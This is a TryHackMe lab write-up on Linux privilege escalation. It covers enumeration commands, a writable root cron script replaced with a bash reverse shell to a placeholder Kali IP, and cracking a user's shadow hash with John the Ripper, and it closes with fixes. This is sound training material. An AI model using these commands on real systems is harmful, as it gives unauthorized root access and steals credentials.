TryHackMe - Linux Privilege Escalation
Room: Linux Privilege Escalation
Learn the fundamentals of Linux privilege escalation. From enumeration to exploitation, with 8 different privilege escalation techniques.

Enumeration
id
whoami
cat /etc/crontab
ls -la /etc/cron.d/
crontab -l
cat /etc/passwd
cat /etc/shadow
sudo -l
find / -perm -4000 2>/dev/null
1. Cron - Writable Script
What was found
Cron job running as root executes a writable script backup.sh.

cat /etc/crontab
ls -l /home/admin/backup.sh
Original content:

#cd /home/admin/1/2/3/Results
#zip -r /home/admin/download.zip ./*
Proof
Replaced content with reverse shell:

#!/bin/bash
bash -i >& /dev/tcp/<KALI_IP>/3333 0>&1
Listener on Kali:

nc -lvnp 3333
Waited for cron to trigger. Got shell:

whoami
# root
id
# uid=0(root) gid=0(root)
Risk
Any writable script executed by root via cron leads to full root compromise.

2. Weak Password Hash - sha512crypt
What was found
User matt has weak password hash in /etc/shadow:

matt:$6$WHmIjebL7MA7KN9A$C4UBJB4WVI37r.Ct3Hbhd3YOcua3AUowO2w2RUNauW8IigHAyVlHzhLrIUxVSGa.twjHc71MoBJfjCTxrkiLR.:18798:0:99999:7:::
Hash format:

$6$ = sha512crypt
WHmIjebL7MA7KN9A = salt
Rest = hashed password
Only the hash field is used for cracking, not 18798:0:99999:7:::.

Proof
echo 'matt:$6$WHmIjebL7MA7KN9A$C4UBJB4WVI37r.Ct3Hbhd3YOcua3AUowO2w2RUNauW8IigHAyVlHzhLrIUxVSGa.twjHc71MoBJfjCTxrkiLR.' > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt
Risk
Weak passwords can be cracked offline and lead to lateral movement / privilege escalation.

Fix
Do not make root cron scripts writable by low-privileged users. Use root:root 755.
Use strong, unique passwords. Enforce password policy.
Use full paths in cron jobs and secure PATH.
Audit SUID binaries, sudo permissions, and cron jobs regularly.
